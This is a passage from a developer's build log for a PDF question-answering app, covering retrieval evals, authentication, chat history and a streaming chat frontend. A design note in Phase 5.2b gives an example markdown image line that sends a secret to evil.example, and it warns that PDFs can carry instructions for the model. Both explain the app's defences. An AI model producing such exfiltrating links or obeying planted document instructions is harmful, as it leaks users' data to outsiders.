3. It asks each question in a new conversation, and compares the cited pages with the expected
   ones.
4. Luna gets the question, the expected answer and the answer of the app, and gives 1 to 5.
5. The cost of each question comes from the usage rows.
6. An experiment is compared with the baseline, question by question.

**Results** (commit `c4027eb`, `gpt-6-luna`, `text-embedding-3-small`, `answer@1`, `judge@1`,
chunks of 512 tokens with 64 overlap):

| Metric | Baseline, top-k 5 | Experiment, top-k 3 |
|---|---|---|
| Correctness, average | 4.53 of 5 | 4.47 of 5 |
| Good answers (4 or 5) | 14/15 | 13/15 |
| Citation hits | 14/15 | 13/15 |
| Retrieval hits | 14/15 | 13/15 |
| Refusal accuracy | 19/20 | 18/20 |
| Latency p50 / p95 | 1.65 s / 3.17 s | 1.68 s / 2.47 s |
| Cost of the app for 20 questions | $0.00617 | $0.00421 |

The rule was fixed before the runs: 3 is better only if no question gets worse. Two got worse and
none got better, so 5 stays. With 3, the app would cost 32% less for each question, but the
typical answer was not faster.

**Questions that failed:**
- **q10, the bonus for recommending a friend: refused in both runs.** The right page was not
  among the 5 passages, so the search failed and not the model. A possible reason, not tested: the
  question does not use the key words of the document ("referral bonus", "colleague"), and that
  page also covers other topics. It is the only failure of the baseline.
- **q14, the stolen laptop: worse with 3.** The page with the deadline for the police was in
  fifth place, so it was cut off. The app then said that the policy does not name a deadline.
- **q16, the price of the dental plan: refused with 5, answered with 3.** With 3, the app said
  that contributions are deducted, but that the amount is not stated. That is true, but the rule
  expects a refusal. The decisive passage was in first place both times, so this is probably
  chance and not an effect of top-k.

**What it cost:**

| | Baseline | Experiment |
|---|---|---|
| Embedding the PDFs | $0.00033 | $0 |
| Questions and answers | $0.00617 | $0.00421 |
| Judge | $0.00065 | $0.00065 |
| Total | $0.00714 | $0.00486 |

Together $0.0120, of at most $0.025 per day. The estimate was $0.0104. It was too low because
OpenAI billed nearly all input at the price for writing to its cache ($0.125 per million tokens),
not at the normal price ($0.10).

**Key concepts:**
- **LLM as a judge:** a model compares two texts by their meaning. A program that compares
  letters would count "three months" and "3 months" as different.
- **Baseline:** the measured starting point. Without it, nobody can say if a change helped.
- **Controlled experiment:** change exactly one thing. Otherwise the reason for a difference
  stays unknown.
- **p50 and p95:** half of all answers were at least as fast as p50, and 95% as p95. An average
  would hide a few very slow answers.
- **Top-k:** how many passages the model gets. More can contain the answer more often, but they
  cost more.

**Decisions:**
- **Top-k, not the chunk size, as the experiment.** Smaller chunks would also change how much
  text the model gets, so two things would change at once.
- **The runner uses the services, not the running API.** Otherwise the conversations would be in
  the development database, and each experiment would need a restart.
- **One eval user that stays.** The daily limit counts per user, so it covers all runs of a day,
  and the PDFs are embedded only once.
- **A real run needs committed code.** Otherwise the saved commit would not describe what was
  measured.
- **The scores were not changed after the review.** q06, q09 and q14 (with 5) got a 4 because
  the expected answer has a detail that the question does not ask for. A 5 would be fair. But
  changing the rules after seeing the result makes a comparison worthless.

**Known limits:**
- One run for each setting, and 20 questions. A difference of one or two questions can be chance.
  Only q14 has a visible cause.
- Luna judges its own answers, because the cost rules allow no other model. All 28 verdicts were
  read by Claude, and I reviewed q06, q09, q10, q14 and q16 myself.
- The latency is measured without HTTP, and p95 is nearly the slowest of 20 answers.
- The documents are few, clean and fictional. With real ones, the results can be worse.
- An honest "the amount is not stated" counts as a wrong answer for questions without an answer.

**Commands:** see `evals/README.md`. Without `--yes`, nothing is paid.

**Verified:**
- 151 targeted tests, ruff and mypy pass. The full test suite was not run.
- A free trial with a fake OpenAI: a run that fails in the middle is saved as incomplete, has no
  metrics and is refused as a baseline.
- The development data had the same checksums before and after the trial and the real runs.
- The result files contain no keys, passwords, addresses of real people or paths of this
  computer.

**Interview Q&A:**
1. *How did you choose top-k?* I measured it. With 3 instead of 5 passages, each question cost
   32% less, but one question lost a fact that was in fifth place. My rule was "no question gets
   worse", so I kept 5. With 20 questions, this is a hint and not a proof.
2. *Can you trust a model as a judge?* Only with care. It gets a correct answer to compare with,
   clear rules for each score, and it must give a reason. I read the reasons. It was strict, and
   it could favour answers of the same model.
3. *How do you find out why an answer was wrong?* I save which pages the search found. For q10,
   the right page was missing, so the search has to improve. A better prompt would not help.

**Gotchas:**
- **The estimate used the wrong input price.** For prompts like ours, calculate with the price
  for writing to the cache.
- **An expected answer should contain only what the question asks for.** Every additional detail
  costs a point.
- **A fake OpenAI must never share a database with the real one.** Otherwise the real run would
  use invented vectors. So a trial has a database of its own.

## 2026-12-17 — Phase 5.1: Login, registration and API client

**Built:** The first real pages of the frontend: login, registration and a protected start page,
in the approved design "7 · Simple white". Behind them is an API client that renews expired
tokens by itself. There is no chat and no upload yet: that is Phase 5.2.

**Files:**
- New in `frontend/src`: `api/` (`session.ts`, `client.ts`, `auth.ts`, `types.ts`),
  `features/auth/`, `features/home/`, `components/`, `layout/Header.tsx`, `lib/`,
  `test/fakeApi.ts`, `vite-env.d.ts`
- New in `frontend`: `playwright.config.ts`, `e2e/auth.spec.ts`, `components.json`
- Changed: `App.tsx`, `main.tsx`, `index.css`, `vite.config.ts`, both `tsconfig` files,
  `package.json`, `favicon.svg`, `README.md`, and `docker-compose.yml` (address of the proxy)

**How it works:**
1. After the login, the access token (15 minutes) is kept in memory, and the refresh token
   (7 days) in `sessionStorage`.
2. `request()` adds the access token to each request. If the answer is 401, it gets a new access
   token and repeats the request once.
3. `AuthProvider` asks `GET /auth/me` who is logged in, and tells the whole app.
4. `ProtectedRoute` sends visitors to the login page. After the login, they return to the page
   they wanted.
5. After a reload, the access token is gone. The refresh token brings a new one.

**Key concepts:**
- **Single flight:** if three requests fail at the same time, one refresh is enough. The others
  wait for the same promise.
- **Race condition:** the result depends on what happens first. Example: the user logs out while
  a refresh is running, and the late answer would log them in again. Here each login is an
  object of its own. A late answer changes only the old object, which nobody uses any more.
- **XSS:** foreign JavaScript that runs in our page. It could read `sessionStorage`. React helps,
  because it shows text as text and never as HTML.
- **Reverse proxy:** the browser asks only Vite, and Vite passes `/api` on to the backend. For
  the browser there is one address, so no CORS rules are needed.
- **`aria-invalid` and `aria-describedby`:** they connect a field with its error text, so that a
  screen reader reads both.

**Decisions:**
- **`sessionStorage` for the refresh token.** `localStorage` would keep it after the browser is
  closed. An httpOnly cookie would be the safest, because JavaScript cannot read it, but it needs
  changes in the backend.
- **Refresh after a 401, not with a timer.** The clock of the user can be wrong, and the server
  decides anyway.
- **Only a 401 of the refresh ends the login.** If the server is down, the token is kept, and the
  user can try again.
- **All loaded data is thrown away at each login and logout**, and running requests are cancelled.
  So the next user of the same tab sees nothing of the previous one.
- **Own checks in the form, no form library.** There are two fields. The server has the last word.
- **react-router 7, not 8.** Version 8 needs React 19.
- **Two colours are not from the design**, which shows no form and no error: a darker edge for
  fields (3.5:1 instead of 1.2:1) and a red for errors (6.6:1).

**Known limits:**
- The logout deletes the tokens in the browser only, because the API has no logout. A stolen
  refresh token works until it expires, after 7 days at most.
- Each tab has its own login.
- The minimum of 12 characters is written down in the frontend too. If the backend changes it,
  `validation.ts` must change as well.
- Only Chrome was tested, and no real screen reader.

**Commands:**
- `make up`, then open http://localhost:5173
- `npm --prefix frontend test` (fast) and `npm --prefix frontend run test:e2e` (needs Chrome, but
  no backend)

**Verified:**
- ESLint, TypeScript and the build pass, 25 unit tests and 7 browser checks pass.
- Against the real backend, with a temporary database that is deleted again: registration, login,
  wrong password, email already taken, reload, logout, and a damaged token. After an access token
  had really expired, three parallel requests caused one refresh.
- With a stopped backend, the pages explain the problem and the login is kept.
- Screenshots with 320, 390, 768 and 1440 px. The page loads nothing from other servers.
- No OpenAI call was possible or made. The backend code was not changed.

**Interview Q&A:**
1. *What happens when the access token expires?* The API answers 401. The client gets a new one
   with the refresh token and repeats the request once. Parallel requests share one refresh. If
   the refresh token is refused as well, the user goes to the login page.
2. *Where do you store tokens, and why?* The access token in memory, the refresh token in
   `sessionStorage`. This survives a reload but not closing the tab. With XSS it could be read,
   so an httpOnly cookie would be better. It needs a change in the backend.
3. *What makes a form accessible?* Real labels, errors as text next to the field, not only in
   red, the focus jumps to the first error, and everything works with the keyboard.

**Gotchas:**
- **`{ email: undefined }` has one key.** `Object.keys(errors).length === 0` was therefore false
  for a correct form, and it was never sent. Check the values, not the number of keys.
- **In React 18, a context needs `.Provider`.** `<AuthContext value=...>` works only in React 19.
- **A disabled button loses the focus.** While sending, the button has `aria-disabled`, and the
  code ignores a second click.
- **New npm packages need a new image:** `docker compose up -d --build frontend`.

## 2026-12-17 — Phase 5.1b: Chat history and cost per answer (backend)

**Built:** Two additions that the chat page needs. Saved conversations can be read, page by page.
And each answer says at its end what it cost. The database schema has not changed.

**Files:**
- New: `services/chat_history.py`, `tests/integration/test_chat_history.py`
- Changed: `api/v1/chat.py`, `api/dependencies.py`, `schemas/chat.py`, `services/chat.py`,
  `repositories/chat.py`, `repositories/usage.py`, one line in `services/cost_guard.py`, a comment
  in `models/usage.py`, `evals/run_evals.py`, and four test files

**How it works:**
1. `GET /api/v1/chat/sessions` lists your conversations, the last used first.
   `GET /api/v1/chat/sessions/{id}` returns one, with its newest messages.
2. Both send a `next_cursor`. Send it back as `cursor` to get the next page.
3. For each question, the server makes a random `execution_id`. The cost guard writes it into the
   usage rows of the search and of the answer.
4. After the answer is saved, the chat adds up exactly these rows. The event `done` then has
   `cost_usd` and `cost_is_estimate`.

**Key concepts:**
- **Correlation ID:** one ID on everything that belongs together. The `request_id` was not good
  enough for costs, because a client may choose it (`X-Request-ID`), and two requests can have
  the same one.
- **Context variable:** a value that all code of one task can see, without passing it through
  each function. Each request has its own.
- **Cursor pagination:** "continue after this entry" instead of "page 3". New entries at the top
  cannot shift the pages, so nothing appears twice.
- **IDOR:** a user changes an ID in the address and sees the data of somebody else. Protection:
  each query has the `user_id` in it, and a foreign ID gives the same 404 as an unknown one.

**Decisions:**
- **The `execution_id` is stored in the existing column `usage_logs.request_id`.** A column of its
  own would need a migration. The log lines of an answer carry both IDs, so the logs can still be
  found.
- **One line of the cost guard had to change:** it prefers the `execution_id` as a label. Limits,
  reservations and settling are the same. The alternative was to overwrite the `request_id`, but
  then the logs would not match the error that the user sees.
- **The cost is read after saving, and a problem there is only logged.** Then `cost_usd` is null.
  The user has paid for the answer and must get it.
- **`cost_usd` is text.** A JSON number can lose digits.
- **The cursor for messages is a message ID.** The `sequence` would be easier, but it counts the
  messages of all users.

**Known limits:**
- Old messages show no cost, because the database does not connect messages with usage rows.
- The cost is calculated from tokens and list prices. It is not the invoice of OpenAI.
- If a conversation is used again while somebody turns pages, it moves to the top. It is seen
  there after the list is loaded again.
- The eval runner compares only runs with the same code. The next experiment needs a new baseline
  (about $0.007).

**Commands:** `docker compose up -d --build api worker`, then
http://localhost:8000/api/v1/docs

**Verified:**
- 413 targeted tests with a fake OpenAI and the real PostgreSQL and ChromaDB, ruff and mypy. The
  full test suite was not run.
- Three questions at the same moment, of two users, all with the same `X-Request-ID`: each answer
  showed the cost of its own usage rows.
- With two users: foreign conversations, messages and cursors give nothing away.
- PostgreSQL uses the existing indexes for both queries.

**Interview Q&A:**
1. *Why not use the request ID to add up the costs?* The client can choose it. Two requests with
   the same ID would show the sum of both. So the server makes its own random ID per answer.
2. *Cursor or offset?* With an offset, an entry that moves to the top shifts all others, and one
   appears twice. Also, the database must count all skipped rows. A cursor starts in the index.
3. *How do you stop users from reading the chats of others?* The user ID comes from the token and
   is part of every query. I tested it with two accounts, also with the cursors of the other one.

**Gotchas:**
- **A generator shares its context variables with its caller.** If an ID is set before a `yield`,
  the caller sees it too, and two answers read in turns would mix. So it is set only while we wait
  for the next piece.
- **`str(Decimal("0.00000031"))` is `"3.1E-7"`.** Format it with `f"{value:f}"`.
- **The eval runner looked for the costs by `request_id`** and would have found $0 for the app.
  Now it takes the cost from `done`.

## 2026-12-17 — Phase 5.1c: New login and registration pages

**Built:** Login and registration now look like Designs 8 and 9: the form on the left, a grey panel
on the right. New users give their name and type the password twice, and four bars show how strong
it is. The header shows the name and its initials.

**Files:**
- Backend, new: `migrations/versions/20261217_1100_add_user_full_name.py`
- Backend, changed: `models/user.py`, `schemas/auth.py`, `schemas/user.py`, `services/auth.py`,
  `api/v1/auth.py`, and five test files
- Frontend, new in `features/auth`: `AuthPanels.tsx`, `FormFields.tsx`, `useAuthForm.ts`,
  `PasswordStrengthMeter.tsx`, `password-strength.ts`; also `lib/initials.ts`, and two test files
- Frontend, changed: `AuthForm`, `AuthLayout`, `LoginPage`, `RegisterPage`, `validation.ts`,
  `Header`, `HomePage`, `Logo`, `icons`, `button`, `input`, `index.css`, `api/auth.ts`,
  `api/types.ts`, `App.test.tsx`, `e2e/auth.spec.ts`

**How it works:**
1. `users.full_name` is a new column that may be empty (`NULL`). Accounts from before have no name
   and work as always. The header then shows their email address.
2. `POST /auth/register` needs a `full_name`. `GET /auth/me` returns it, or `null`.
3. `useAuthForm` holds what both pages share: the input, the errors, the focus and the sending.
   Each page only lists its fields and its checks.
4. The second password is compared in the browser and never sent.
5. From 1072 px there are two halves, like in the design. Below that, only the form is shown.

**Key concepts:**
- **Safe migration:** adding a column that may be `NULL` changes no existing row. The old version
  of the app can even keep running, because it does not know the column.
- **Expand first, then use:** first the database gets the new column, then the new code starts.
  The other way round, the new code would ask for a column that does not exist.
- **Bidirectional characters:** invisible characters can turn the text around them, so a name
  could look like another one. They are refused. All letters of all languages are allowed.
- **Grapheme:** what people see as one character. "नि" is two for JavaScript. `Intl.Segmenter`
  finds the real first character for the initials.

**Decisions:**
- **`NULL` for old accounts, no invented name.** A required column would need a name for
  everybody. A rule in the database refuses empty texts, so "no name" always looks the same.
- **The strength is only advice.** The one hard rule is still 12 characters. Rejected: the package
  `zxcvbn`. It knows more bad passwords, but it is large. Our 30 lines look at the length, the
  kinds of characters, some common words and the user's own name.
- **Left out from the design:** Google login, "Forgot password?", "Keep me signed in", and Terms
  and Privacy. Nothing stands behind them.
- **Changed texts:** 12 characters and not 8, and only PDFs and pages until Phase 6. The example
  on the login page is true: it is on page 4 of `sample_data/security-policy.pdf`.
- **Darker edge of the form fields than in the design:** its contrast of 1.4:1 is too low.
- **The panel is hidden on small screens.** The design puts it below the form, which makes the
  registration about 1,800 px long on a phone.

**Known limits:**
- Old accounts cannot add a name, because there is no profile page.
- The strength cannot know if a password was stolen somewhere else.
- Going back (`alembic downgrade`) deletes all names.

**Commands:**
- Backup, always outside of the repository:
  `docker exec documind-postgres-1 pg_dump -U documind -d documind -Fc > ../documind-backups/NAME.dump`
  (in Git Bash; Windows PowerShell damages such a file)
- Migration: `make migrate`. Then `docker compose up -d --build api worker frontend`
- Chrome checks: `npm run test:e2e` in `frontend`

**Verified:**
- The backup was restored into a second database, and all rows were equal. After the migration of
  the development database, all 4 accounts and 12 usage rows were unchanged.
- That database has no documents. So a test migrates an old account with a document, forwards and
  backwards, and compares both rows.
- 196 targeted backend tests, 45 frontend tests, 9 checks in Chrome, ruff, mypy, ESLint and the
  build. The full backend suite was not run.
- The whole way through the pages with the real backend and a temporary database: three requests
  after a real token expiry gave one refresh, and no name was in the logs.

**Interview Q&A:**
1. *How do you add a column to a table that is in use?* Allow `NULL`, so no row must change and
   the old code still works. Migrate first, then start the new code. Before that, a backup that
   was really restored once.
2. *Why does the server not check the second password?* It only protects from typing errors, and
   only the browser sees both fields. For the server, the second one has no new information.
3. *Why no rule like "one number and one symbol"?* People then write `Password1!`. Length helps
   more. So 12 characters are required, and the rest is advice.

**Gotchas:**
- **The initials made the header 24 px too wide on a screen of 320 px.** The checks had only looked
  at login and registration. Now they also open the page after the login.
- **`prettier --write` without a config changed the style of 42 files.** This project has none. The
  options are `--no-semi --single-quote --print-width 100`, and only for files that you changed.
- **The word for the strength needs a place that is always on the page.** Screen readers announce
  changes inside of a `role="status"`, but often not a new one.

## 2026-12-17 — Phase 5.1d: Password minimum of 9 characters

**Built:** A new password needs at least 9 characters. Before, it was 12 (see Phase 5.1c).

**Files:** `schemas/auth.py`, `validation.ts`, `password-strength.ts`, `RegisterPage.tsx`, and the
tests `test_auth_routes.py`, `App.test.tsx`, `password-strength.test.ts`

**How it works:** The server has the rule (`min_length=9`). The frontend has one constant,
`MIN_PASSWORD_LENGTH`, and all its texts use it. Existing accounts are not affected, because the
login does not check the length.

**Key concepts:**
- **Online and offline guessing:** online, an attacker must ask our server each time. Offline, they
  have stolen the database and can try without limits. Argon2 makes each try slow, but short
  passwords are still found first.

**Decisions:** 9 characters are easier to accept for users, but weaker than 12. So the strength bars
still give "Good" only from 12 characters with mixed kinds, or from 16. Rejected: the same bars for
9 characters, because the advice would be wrong.

**Commands:** `docker compose up -d --build api frontend`, then http://localhost:5173/register

**Verified:** 50 backend tests, 46 frontend tests, 9 Chrome checks, ruff, mypy, ESLint and the build.
8 characters are refused and 9 are accepted.

**Interview Q&A:**
1. *Why is the rule in the frontend and the backend?* The frontend answers faster. Only the backend
   protects, because anybody can call the API without our page.
2. *Is a minimum of 9 enough?* It is a compromise. Login attempts need a rate limit as well, which is
   planned, and the bars recommend longer passwords.
3. *What happens to old passwords when the rule changes?* Nothing. Only their hashes are stored, so
   the length is not even known. The rule counts for new passwords.

**Gotchas:** The strength meter used "three kinds of characters" without a length. With the new
minimum, `Ab1!Cd2?E` would have been "Good".

## 2026-12-17 — Phase 5.2a: App layout, documents and upload

**Built:** The app now looks like Design 7: header with a user menu, sidebar, and a page for the
documents. You can upload PDFs and watch their status change until they are ready.

**Files (all in `frontend`):**
- New in `src/layout`: `AppLayout.tsx`, `Sidebar.tsx`, `MobileMenu.tsx`, `UserMenu.tsx`
- New in `src/features/documents`: `DocumentsPage.tsx`, `DocumentList.tsx`,
  `DocumentStatusLabel.tsx`, `UploadArea.tsx`, `UploadProvider.tsx`, `upload-context.ts`,
  `useDocuments.ts`, `useFileDrop.ts`, `file-check.ts`, `document-types.ts`, `documents.test.tsx`
- New: `src/api/documents.ts`, `src/lib/format.ts`, `src/test/app.tsx`, `e2e/backend.ts`,
  `e2e/documents.spec.ts`
- Changed: `App.tsx`, `Header.tsx`, `api/client.ts`, `api/types.ts`, `button.tsx`, `icons.tsx`,
  `AuthPanels.tsx`, `package.json`, `package-lock.json`, and the existing tests
- Removed: `HomePage.tsx`, which was only a placeholder

**How it works:**
1. `AppLayout` is around every page of a logged-in user. The page itself appears in its `<Outlet>`.
2. `useDocuments` loads the list. The sidebar and the page use the same data, so there is one
   request and not two.
3. While a PDF waits or is processed, the list is loaded again every two seconds. Then it stops.
4. `UploadProvider` takes files from the button, the sidebar or a drop anywhere on the page. It
   checks them and sends them one after the other.
5. A new document appears in the list at once. Duplicates and problems stay visible until the user
   removes them.

**Key concepts:**
- **Server state:** data that belongs to the server, such as the documents. TanStack Query keeps a
  copy, shares it and knows when to load it again. `useState` is only for things of the page.
- **Polling:** asking again and again for news. Simple, and good enough for a few seconds.
- **Context provider above the pages:** it stays when the page changes, so an upload continues.
- **`forwardRef`:** lets a parent reach the real button inside of our component. Radix needs it to
  give the keyboard focus back when a menu closes. React 19 does not need it any more.
- **`multipart/form-data`:** the format for files. The browser writes the header itself, because
  only it knows the line that separates the parts.

**Decisions:**
- **Polling, not WebSockets.** The API has no push, and a list of at most 100 is small.
- **Only PDFs.** The API also takes images and videos, but nothing processes them before Phase 6.
  They would wait forever. Old ones are shown as "Not supported yet", and we do not poll for them.
- **One upload after the other.** Parallel uploads of 20 MB would slow each other down, and the
  order of the list would be random.
- **`radix-ui` for the menus.** Focus, Escape and arrow keys are hard to get right. Rejected: our
  own menu. The JavaScript grew from 86 to 121 KB (compressed), mostly because of this.
- **Left out:** New Chat, Chat and Chat History (5.2b and 5.2c), and for now everything without a
  function: model selector, notifications, settings, help, and the "•••" menu of a document.

**Known limits:**
- No progress in percent, because `fetch` does not report it for uploads.
- Uploads in progress are lost when the page is reloaded.
- `MAX_UPLOAD_MB` in `file-check.ts` must be changed by hand if the backend changes it.

**Commands:** `docker compose up -d --build frontend` (there is a new package), then
http://localhost:5173. Checks in Chrome: `npm run test:e2e`.

**Verified:**
- 58 frontend tests, 17 checks in Chrome, ESLint and the build. The backend has not changed, so its
  tests were not run.
- Positions, sizes and colours of the header and the sidebar are compared with the rendered export
  of Design 7.
- The whole way with the real API, worker, PostgreSQL and ChromaDB in a separate copy, and with a
  fake OpenAI: three PDFs became ready, then the polling stopped. Also a duplicate, a fake PDF, a
  damaged PDF, and uploading the damaged one again.

**Interview Q&A:**
1. *How does the user see that a document is ready?* The page asks every two seconds, but only while
   something is in progress. For many users, I would let the server push the news.
2. *What happens to waiting uploads after a logout?* They are cancelled. Otherwise the next file
   would go into the account of the next user in the same tab. There is a test for this.
3. *Why check a file in the browser if the server does it too?* To answer before 20 MB are sent. The
   server also looks at the content, because a name like `x.pdf` proves nothing.

**Gotchas:**
- **The focus was lost after closing the menu.** Our `Button` had no `forwardRef`. The tests in jsdom
  only printed a warning. The check in a real Chrome failed.
- **The list was loaded twice after the login,** by the sidebar and then by the page. A `staleTime`
  of five seconds lets them share it.
- **A file that misses the drop area replaces the whole app,** because the browser opens it. So the
  whole window takes files.
- **Vite 8 allows one dev server per folder.** Stop `npm run dev` before `npm run test:e2e`. The one
  in Docker does not matter.

## 2026-12-17 — Phase 5.2b: Streaming chat with sources and cost

**Built:** You can now ask questions in the browser. The answer appears while it is written, with
clickable citations, a panel with the sources, a copy button, the time it took and what it cost.
You can stop an answer and start a new chat.

**Files (all in `frontend`):**
- New in `src/api`: `event-stream.ts` (reads the stream), `chat.ts` (asks a question)
- New in `src/features/chat`: `ChatPage.tsx`, `ChatProvider.tsx`, `chat-context.ts`,
  `Composer.tsx`, `ExchangeView.tsx`, `AnswerText.tsx`, `answer-format.ts`, `SourcesPanel.tsx`,
  `CopyButton.tsx`, `sources.ts`, `question.ts`, `useFollowBottom.ts`
- New: `src/layout/PageCard.tsx`, `src/lib/useMediaQuery.ts`
- New tests: `event-stream.test.ts`, `answer-format.test.ts`, `chat.test.tsx`, `e2e/chat.spec.ts`
- Changed: `App.tsx`, `AppLayout.tsx`, `Sidebar.tsx`, `DocumentsPage.tsx`, `UploadArea.tsx`,
  `icons.tsx`, `api/client.ts`, `api/types.ts`, `lib/format.ts`, and the existing tests

**How it works:**
1. `ChatProvider` holds the conversation. It is above the pages, so an answer continues while you
   look at your documents.
2. `askQuestion()` sends the question with `fetch`. `readEvents()` cuts the stream into events:
   `text` (a piece of the answer), `done` (sources and cost) or `error`.
3. Each piece is added to the answer, and React draws it again. Our backend sends whole statements,
   because it first checks that each one has a citation.
4. An answer is complete only after `done`. If the connection ends before that, the user sees that
   the answer is incomplete.
5. A click on `[1]` marks source 1. Wide screens show the sources as a third column, medium ones
   at the right, and phones from below.

**Key concepts:**
- **Server-Sent Events (SSE):** one long response with small text events, each ended by an empty
  line. The network can cut it anywhere, even inside of one character, so the reader keeps the rest
  until the next piece arrives.
- **`AbortController`:** a switch that cancels a request. The stop button uses it. The server
  notices the closed connection and stops the paid call as well.
- **XSS (cross-site scripting):** foreign text that runs as code in our page. The text of an answer
  is not trustworthy, because a PDF can contain instructions for the model.
- **Data leak through images:** an answer with `![](https://evil.example/?q=secret)` would send data
  away as soon as it is drawn. So we never create images or links from an answer.

**Decisions:**
- **`fetch`, not `EventSource`.** `EventSource` can only send GET without our login header. It also
  connects again by itself, which would ask and pay for the question twice.
- **Our own small formatter (62 lines), not a Markdown library.** It knows paragraphs, lists, bold
  text and citations, and nothing that can load or run something. If we ever need tables or code,
  a library with a strict list of allowed elements is better.
- **A question is never asked again automatically.** After a problem it is back in the input, and the
  user decides. The only exception is an expired login: the server refuses it before any work.
- **The cost comes from the server, the time from the browser.** The cost is what the server has
  recorded. The time is what the user has really waited.
- **"≈" for estimates.** If OpenAI did not report the tokens, we know only the highest possible cost.
- **Left out:** quoted passages and the page preview (the API does not send the text of a source),
  thumbs, "ask again", suggested questions, share and star. They would be buttons without a
  function.

**Known limits:**
- The backend does not know the earlier questions of a chat. The hint below the input says so.
- The conversation is lost when the page is reloaded. The server has saved it, and Phase 5.2c shows it.
- Answers that were stopped or interrupted are not saved, but they count towards the daily limit
  with their highest possible cost (about $0.002), because OpenAI does not tell us the real one.
- The *backend* tries up to three times if OpenAI refuses a call before the first text (Phase 2.2).
  The browser still sends one request.

**Commands:** `docker compose up -d --build frontend`, then http://localhost:5173. Checks in
Chrome: `npm run test:e2e` (stop `npm run dev` first).

**Verified:**
- 89 frontend tests, 26 checks in Chrome, ESLint and the build. The backend has not changed, so its
  tests were not run.
- Positions, sizes and colours are compared with the rendered export of Design 7, with the same
  question and answer.
- The whole way in a separate copy with the real API, worker, PostgreSQL and ChromaDB, and a fake
  OpenAI: answer, refusal, stop, a broken-off answer, HTML in an answer, OpenAI not reachable, the
  daily limit, another page during an answer, and a logout during an answer. Every question was sent
  exactly once. No paid calls.

**Interview Q&A:**
1. *How do you render an answer of an LLM safely?* I treat it like input of a stranger. I parse it
   into my own small data structure and let React draw it as text. There is no
   `dangerouslySetInnerHTML`, and no links or images. A test in a real browser proves that a
   harmful answer loads nothing.
2. *What if the connection breaks in the middle?* Without the `done` event the answer is not complete,
   even if the text looks fine. I say so, and that it may have been saved and charged. I do not ask
   again, because that could cost twice.
3. *How does "stop" save money?* The browser closes the connection, the backend notices it and closes
   its stream to OpenAI. We then count the highest possible cost, because the real one is unknown.

**Gotchas:**
- **The focus was lost after closing the sources.** Radix gives it back only to its own trigger
  button, but our dialog is opened by a citation. Now it remembers which one it was.
- **The end of an answer was hidden behind the input** on a small phone, because the placeholder
  needed three lines. Found in the screenshots, and now there is a check for it.
- **The fake `fetch` did not cancel a stream,** so the test of the stop button failed although the
  button worked. Now it behaves like the real one.
- **Stopping Vite can leave a process behind on Windows.** Then the next start reports "another Vite
  dev process". The message contains the number of the process to stop.

## 2026-12-17 — Phase 5.2c: Chat history

**Built:** Your chats stay. The sidebar shows the last five, a page shows all of them, and a reload
brings back the conversation with its citations. This completes the frontend of Phase 5.

**Files (all in `frontend`):**
- New in `src/features/chat`: `Conversation.tsx` (from `ChatPage.tsx`), `AllChatsPage.tsx`,
  `useChats.ts`, `saved-chat.ts`, `history.test.tsx`. New check: `e2e/history.spec.ts`
- Changed: `ChatPage.tsx`, `ChatProvider.tsx`, `chat-context.ts`, `Composer.tsx`,
  `ExchangeView.tsx`, `SourcesPanel.tsx`, `App.tsx`, `Sidebar.tsx`, `PageCard.tsx`, `icons.tsx`,
  `api/chat.ts`, `api/types.ts`, `lib/format.ts`, and test helpers

**How it works:**
1. Each chat has an address, `/chats/<ID>`. A new chat starts at `/` and gets its address with the
   first saved answer. After a reload, the page reads the ID and loads the chat.
2. `useChats` loads the list, 20 at a time. The sidebar and the page share it, so there is one
   request.
3. `useSavedChat` loads the newest ten questions. "Show earlier questions" loads the ten before.
4. `toExchanges` turns saved messages into questions with answers. `mergeExchanges` adds those of
   this visit, and an answer that is in both appears only once.
5. After an answer, the list is marked as out of date and loaded again. So the chat moves to the
   top.

**Key concepts:**
- **Cursor pagination in the browser:** we keep the pages and ask for the next one with the
  `next_cursor` of the last one. We never look inside of a cursor. `useInfiniteQuery` does the work.
- **The address as state:** what belongs to the page (which chat) is in the URL. Then reload, back
  button and bookmarks work without extra code.
- **Cache invalidation:** telling the cache that its copy is old. We do it when we know that
  something has changed, instead of asking all the time.
- **Transition:** React prepares the next screen before it replaces the old one. "New Chat" resets
  the chat and changes the address in the same transition, so they are never mixed.

**Decisions:**
- **The server is the only place for saved chats.** Rejected: `localStorage`. It would be a second
  copy that can be wrong, and the next user of the computer could read it.
- **Buttons to load more, not endless scrolling.** A button works with the keyboard and is easy to
  understand. With endless scrolling, you never reach the end of the page.
- **One answer at a time, also across chats.** You can read other chats meanwhile, but not ask
  there. Two answers would make the limit and the stop button confusing.
- **The sources name their question** ("For: …") if a chat has several answers.
- **Long titles:** one line on wide screens, two on phones.

**Known limits:**
- Saved answers show no cost and no duration, because the API does not return them. They are
  visible until you open another chat or reload the page.
- Chats cannot be renamed, deleted or searched, because the API cannot do it.
- Answers that were stopped or failed are not saved, so they are gone after a reload.

**Commands:** `docker compose up -d --build frontend`, then http://localhost:5173. Checks in
Chrome: `npm run test:e2e` (stop `npm run dev` first).

**Verified:**
- Frontend: 99 unit tests and 36 checks in Chrome passed; ESLint and the build are clean.
- Backend (no code changed in 5.2): 1,037 of 1,040 tests passed, 2 skipped, **1 failed**, coverage
  98 %, 19.5 minutes. ruff and mypy are clean. The failed test is
  `test_documents_compete_for_the_budget_of_one_user[no problems]`, see Gotchas. It had passed in
  an attempt 30 minutes earlier with the same code, which a time limit stopped after 188 tests.
- With the real API, worker, PostgreSQL and ChromaDB in a separate copy, and a fake OpenAI: the same
  conversation after a reload, 25 chats and 15 questions in pages without duplicates, an old chat
  continued, and a second user who cannot open the chat of the first one. All cases of 5.2b again.
  No paid calls.
- Positions and sizes of the history are compared with the rendered export of Design 7.

**Interview Q&A:**
1. *How do you restore a chat after a reload?* Its ID is in the address, and the messages with their
   sources are in PostgreSQL. The browser stores nothing but the login.
2. *The server sends a new answer, and a moment later the saved chat with the same answer. How do you
   avoid showing it twice?* Both have the message ID. I keep the one of this visit, because only it
   knows its cost and duration.
3. *Can a user open the chat of somebody else with its address?* No. The server looks for the ID
   together with the user of the token and answers 404, the same as for an ID that does not exist.

**Gotchas:**
- **The whole page could be scrolled, with an empty area below.** Texts only for screen readers are
  `position: absolute`. Without a positioned parent, they ignored the scroll area and made the
  document longer. `relative` on the scroll area fixes it. It was there since 5.2b, but only long
  chats showed it. I saw it in a screenshot, and now there is a check for it.
- **`line-clamp` with padding shows a part of the next line.** Put the padding on the parent.
- **In development, requests appear twice.** React's `StrictMode` starts everything twice on purpose
  to find mistakes. The built app does not.
- **A backend test failed because the disk was slow.** Ten documents ask for the budget of one user,
